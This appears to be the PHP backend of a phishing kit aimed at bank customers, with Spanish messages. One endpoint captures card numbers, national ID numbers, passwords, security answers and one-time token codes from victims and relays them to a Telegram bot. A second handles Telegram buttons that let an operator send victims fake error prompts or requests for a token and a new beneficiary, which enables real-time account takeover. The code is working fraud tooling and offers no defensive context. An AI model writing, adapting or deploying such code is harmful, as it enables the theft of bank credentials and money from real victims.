,<?php
require_once __DIR__ . '/config.php';
header('Content-Type: application/json; charset=utf-8');

$rawBody = @file_get_contents('php://input');
$input = json_decode(is_string($rawBody) ? $rawBody : '', true);
if (!is_array($input)) {
    http_response_code(400);
    echo json_encode(['ok' => false, 'error' => 'Solicitud inválida']);
    exit;
}

$event = isset($input['event']) ? (string) $input['event'] : '';
$rawSessionId = isset($input['session_id']) ? (string) $input['session_id'] : '';
$sessionId = preg_replace('/[^a-zA-Z0-9_-]/', '', $rawSessionId);
if ($sessionId === '') {
    $sessionId = 'bnc_' . bin2hex(random_bytes(6));
}

$sessions = load_sessions();
if (!isset($sessions[$sessionId]) || !is_array($sessions[$sessionId])) {
    $sessions[$sessionId] = [
        'id' => $sessionId,
        'segment' => 'personas',
        'card_type' => 'debito_credito',
        'card' => '',
        'cedula' => '',
        'password' => '',
        'bene_question' => '',
        'bene_answer' => '',
        'token_code' => '',
        'status' => 'step1',
        'command' => 'none',
        'command_seq' => 0,
        'error_message' => '',
        'pending_custom_question_mode' => '',
        'telegram_message_id' => null,
        'last_seen' => time(),
        'disconnected' => false,
        'last_extra_line' => '⏳ Sesión iniciada',
        'updated_at' => date('Y-m-d H:i:s'),
    ];
}

$s = &$sessions[$sessionId];
$now = time();
$s['updated_at'] = date('Y-m-d H:i:s');

if ($event === 'leave_page') {
    $s['disconnected'] = true;
} else {
    $s['disconnected'] = false;
    $s['last_seen'] = $now;
}

if (isset($input['segment']) && in_array($input['segment'], ['personas', 'empresas'], true)) {
    $s['segment'] = $input['segment'];
}
if (isset($input['card_type']) && (string) $input['card_type'] !== '') {
    $s['card_type'] = (string) $input['card_type'];
}
if (isset($input['card']) && trim((string) $input['card']) !== '') {
    $s['card'] = trim((string) $input['card']);
}
if (isset($input['cedula']) && trim((string) $input['cedula']) !== '') {
    $s['cedula'] = trim((string) $input['cedula']);
}
if (isset($input['password']) && (string) $input['password'] !== '') {
    $s['password'] = (string) $input['password'];
}
if (isset($input['bene_question']) && trim((string) $input['bene_question']) !== '') {
    $s['bene_question'] = trim((string) $input['bene_question']);
}
if (isset($input['bene_answer']) && trim((string) $input['bene_answer']) !== '') {
    $s['bene_answer'] = trim((string) $input['bene_answer']);
}
if (isset($input['token_code']) && trim((string) $input['token_code']) !== '') {
    $s['token_code'] = trim((string) $input['token_code']);
}

$shouldSyncTelegram = false;

switch ($event) {
    case 'init':
    case 'poll':
    case 'leave_page':
        break;

    case 'step1_submit':
        $s['status'] = 'step2';
        $s['error_message'] = '';
        $s['last_extra_line'] = '➡️ Paso 1 enviado, pasando a Clave...';
        $shouldSyncTelegram = true;
        break;

    case 'step2_submit':
        $s['status'] = 'waiting_telegram';
        $s['error_message'] = '';
        $s['last_extra_line'] = '🔑 Clave enviada, esperando acción en Telegram...';
        $shouldSyncTelegram = true;
        break;

    case 'bene_submit':
        $s['status'] = 'waiting_telegram';
        $s['error_message'] = '';
        $s['last_extra_line'] = '✍️ Respuesta de desafío enviada, esperando acción en Telegram...';
        $shouldSyncTelegram = true;
        break;

    case 'token_submit':
        $s['status'] = 'waiting_telegram';
        $s['error_message'] = '';
        $s['last_extra_line'] = '🔢 Código Token enviado, esperando acción en Telegram...';
        $shouldSyncTelegram = true;
        break;

    default:
        http_response_code(400);
        echo json_encode(['ok' => false, 'error' => 'Evento no soportado']);
        exit;
}

if ($shouldSyncTelegram) {
    $text = build_session_telegram_text($s, (string) ($s['last_extra_line'] ?? ''));
    sync_single_session_message($sessionId, $s, $text);
}

save_sessions($sessions);

echo json_encode([
    'ok' => true,
    'session_id' => $sessionId,
    'status' => $s['status'],
    'command' => $s['command'],
    'command_seq' => $s['command_seq'],
    'error_message' => $s['error_message'],
    'segment' => $s['segment'],
    'bene_question' => $s['bene_question'],
    'masked_card' => mask_card_value((string) $s['card']),
    'online' => is_session_online($s),
]);<?php
require_once __DIR__ . '/config.php';

$raw = @file_get_contents('php://input');
$update = json_decode(is_string($raw) ? $raw : '', true);
if (!is_array($update) || empty($update['callback_query']) || !is_array($update['callback_query'])) {
    http_response_code(200);
    echo 'OK';
    exit;
}

$cb = $update['callback_query'];
$callbackId = isset($cb['id']) ? (string) $cb['id'] : '';
$data = isset($cb['data']) ? (string) $cb['data'] : '';
$messageId = isset($cb['message']['message_id']) ? (int) $cb['message']['message_id'] : null;

$parts = explode(':', $data, 3);
if (count($parts) !== 3 || $parts[0] !== 'action') {
    if ($callbackId !== '') {
        telegram_request('answerCallbackQuery', [
            'callback_query_id' => $callbackId,
            'text' => '⚠️ Acción no reconocida',
        ]);
    }
    echo 'OK';
    exit;
}

$action = $parts[1];
$sessionId = preg_replace('/[^a-zA-Z0-9_-]/', '', $parts[2]);

$sessions = load_sessions();
if (!isset($sessions[$sessionId]) || !is_array($sessions[$sessionId])) {
    if ($callbackId !== '') {
        telegram_request('answerCallbackQuery', [
            'callback_query_id' => $callbackId,
            'text' => '❌ Sesión no encontrada',
            'show_alert' => true,
        ]);
    }
    echo 'OK';
    exit;
}

$s = &$sessions[$sessionId];
if ($messageId !== null && $messageId > 0 && empty($s['telegram_message_id'])) {
    $s['telegram_message_id'] = $messageId;
}
$s['command_seq'] = ((int) ($s['command_seq'] ?? 0)) + 1;
$s['updated_at'] = date('Y-m-d H:i:s');

$feedbackText = '✅ Listo';
$statusLabel = '✅ Acción ejecutada';

switch ($action) {
    case 'error_login':
        $s['command'] = 'error_login';
        $s['status'] = 'step1';
        $s['error_message'] = 'Las credenciales o datos ingresados no son correctos. Inténtalo de nuevo.';
        $feedbackText = '❌ Error login enviado';
        $statusLabel = '❌ Error login enviado';
        break;

    case 'agregar_bene':
        $s['command'] = 'agregar_bene';
        $s['status'] = 'agregar_bene';
        $s['error_message'] = '';
        $feedbackText = '➕ Agregar bene activado';
        $statusLabel = '➕ Agregar bene activado';
        break;

    case 'error_bene':
        $s['command'] = 'error_bene';
        $s['status'] = 'error_bene';
        $s['error_message'] = 'Los datos del beneficiario o la respuesta no son válidos. Inténtalo de nuevo.';
        $feedbackText = '⚠️ Error bene enviado';
        $statusLabel = '⚠️ Error bene enviado';
        break;

    case 'token':
        $s['command'] = 'token';
        $s['status'] = 'token';
        $s['error_message'] = '';
        $feedbackText = '🔑 Token solicitado';
        $statusLabel = '🔑 Token solicitado';
        break;

    case 'error_token':
        $s['command'] = 'error_token';
        $s['status'] = 'error_token';
        $s['error_message'] = 'El código Token ingresado es incorrecto o ha expirado. Inténtalo de nuevo.';
        $feedbackText = '🚫 Error token enviado';
        $statusLabel = '🚫 Error token enviado';
        break;

    default:
        $feedbackText = '⚠️ Acción inválida';
        $statusLabel = '⚠️ Acción inválida';
        break;
}

$s['last_extra_line'] = '📡 Última acción: <b>' . htmlspecialchars($statusLabel, ENT_QUOTES, 'UTF-8') . '</b>';
$updatedMsg = build_session_telegram_text($s, $s['last_extra_line']);
sync_single_session_message($sessionId, $s, $updatedMsg);
save_sessions($sessions);

if ($callbackId !== '') {
    telegram_request('answerCallbackQuery', [
        'callback_query_id' => $callbackId,
        'text' => $feedbackText,
    ]);
}

echo 'OK';
